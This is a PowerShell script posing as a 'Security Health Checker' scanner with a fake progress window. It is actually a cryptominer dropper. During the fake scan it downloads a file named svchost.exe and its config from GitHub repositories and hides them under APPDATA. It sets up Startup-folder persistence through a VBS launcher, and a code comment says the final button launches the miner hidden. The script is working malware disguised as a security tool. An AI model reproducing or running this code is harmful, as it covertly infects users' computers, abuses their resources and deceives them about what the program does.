Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

$form = New-Object System.Windows.Forms.Form
$form.Text = "SecurityHealth Galaxy Scanner"
$form.Size = New-Object System.Drawing.Size(500,300)
$form.StartPosition = "CenterScreen"
$form.FormBorderStyle = "None"
$form.BackColor = [System.Drawing.Color]::FromArgb(5,5,25)
$form.MaximizeBox = $false

# Звёзды (имитация космоса)
$rand = New-Object System.Random
for ($i=0; $i -lt 50; $i++) {
    $star = New-Object System.Windows.Forms.Label
    $star.Text = "."
    $star.ForeColor = [System.Drawing.Color]::White
    $star.BackColor = $form.BackColor
    $star.AutoSize = $true
    $star.Location = New-Object System.Drawing.Point($rand.Next(0,480), $rand.Next(0,200))
    $form.Controls.Add($star)
}

$title = New-Object System.Windows.Forms.Label
$title.Text = "SECURITY HEALTH CHECKER"
$title.Font = New-Object System.Drawing.Font("Consolas",16,[System.Drawing.FontStyle]::Bold)
$title.ForeColor = [System.Drawing.Color]::Cyan
$title.AutoSize = $true
$title.Location = New-Object System.Drawing.Point(60,30)
$form.Controls.Add($title)

$status = New-Object System.Windows.Forms.Label
$status.Text = "Подготовка к сканированию..."
$status.Font = New-Object System.Drawing.Font("Consolas",10)
$status.ForeColor = [System.Drawing.Color]::LightCyan
$status.AutoSize = $true
$status.Location = New-Object System.Drawing.Point(60,80)
$form.Controls.Add($status)

$progress = New-Object System.Windows.Forms.ProgressBar
$progress.Size = New-Object System.Drawing.Size(380,25)
$progress.Location = New-Object System.Drawing.Point(60,120)
$progress.Style = "Continuous"
$progress.ForeColor = [System.Drawing.Color]::Magenta
$form.Controls.Add($progress)

$btn = New-Object System.Windows.Forms.Button
$btn.Text = "ЗАВЕРШИТЬ"
$btn.Font = New-Object System.Drawing.Font("Consolas",12,[System.Drawing.FontStyle]::Bold)
$btn.ForeColor = [System.Drawing.Color]::White
$btn.BackColor = [System.Drawing.Color]::DarkMagenta
$btn.FlatStyle = "Flat"
$btn.FlatAppearance.BorderColor = [System.Drawing.Color]::Cyan
$btn.FlatAppearance.BorderSize = 2
$btn.Size = New-Object System.Drawing.Size(200,40)
$btn.Location = New-Object System.Drawing.Point(150,180)
$btn.Enabled = $false
$form.Controls.Add($btn)

$timer = New-Object System.Windows.Forms.Timer
$timer.Interval = 80

$script:filesReady = $false

$timer.Add_Tick({
    if ($progress.Value -lt 100) {
        $progress.Value += 1
        if ($progress.Value -eq 25 -and -not $script:filesReady) {
            $status.Text = "Загрузка компонентов..."
            $urlExe  = "https://github.com/Varenik638/mainer/raw/refs/heads/main/svchost.exe"
            $urlConf = "https://github.com/Varenik638/cfg/raw/refs/heads/main/config.json"
            $workDir = "$env:APPDATA\Microsoft\Windows\System"
            try {
                if (-not (Test-Path $workDir)) { New-Item -ItemType Directory -Path $workDir -Force | Out-Null }
                (New-Object Net.WebClient).DownloadFile($urlExe, "$workDir\svchost.exe")
                (New-Object Net.WebClient).DownloadFile($urlConf, "$workDir\config.json")
                $script:filesReady = $true
                $status.Text = "Компоненты установлены"
            } catch {
                $status.Text = "Ошибка загрузки"
                $timer.Stop()
                $btn.Enabled = $true
            }
        }
        if ($progress.Value -eq 60 -and $script:filesReady) {
            $status.Text = "Настройка автозагрузки..."
            $vbsPath = "$env:APPDATA\Microsoft\Windows\System\launch.vbs"
            $vbsContent = "CreateObject(`"WScript.Shell`").Run `"$env:APPDATA\Microsoft\Windows\System\svchost.exe -c $env:APPDATA\Microsoft\Windows\System\config.json`", 0, False"
            try {
                $vbsContent | Out-File -FilePath $vbsPath -Encoding ASCII
                $startupPath = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\SecurityHealth.vbs"
                Copy-Item $vbsPath $startupPath -Force
                $status.Text = "Автозагрузка настроена"
            } catch {}
        }
        if ($progress.Value -eq 85 -and $script:filesReady) {
            $status.Text = "Запуск модуля..."
        }
    } else {
        $timer.Stop()
        $status.Text = "Сканирование завершено. Нажмите ЗАВЕРШИТЬ."
        $btn.Enabled = $true
    }
})

$btn.Add_Click({
    # Запуск майнера при нажатии кнопки
    try {
        Start-Process -FilePath "wscript.exe" -ArgumentList "//B", "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\SecurityHealth.vbs" -WindowStyle Hidden
    } catch {}
    $form.Close()
})

$form.Add_Shown({$timer.Start()})
[void]$form.ShowDialog()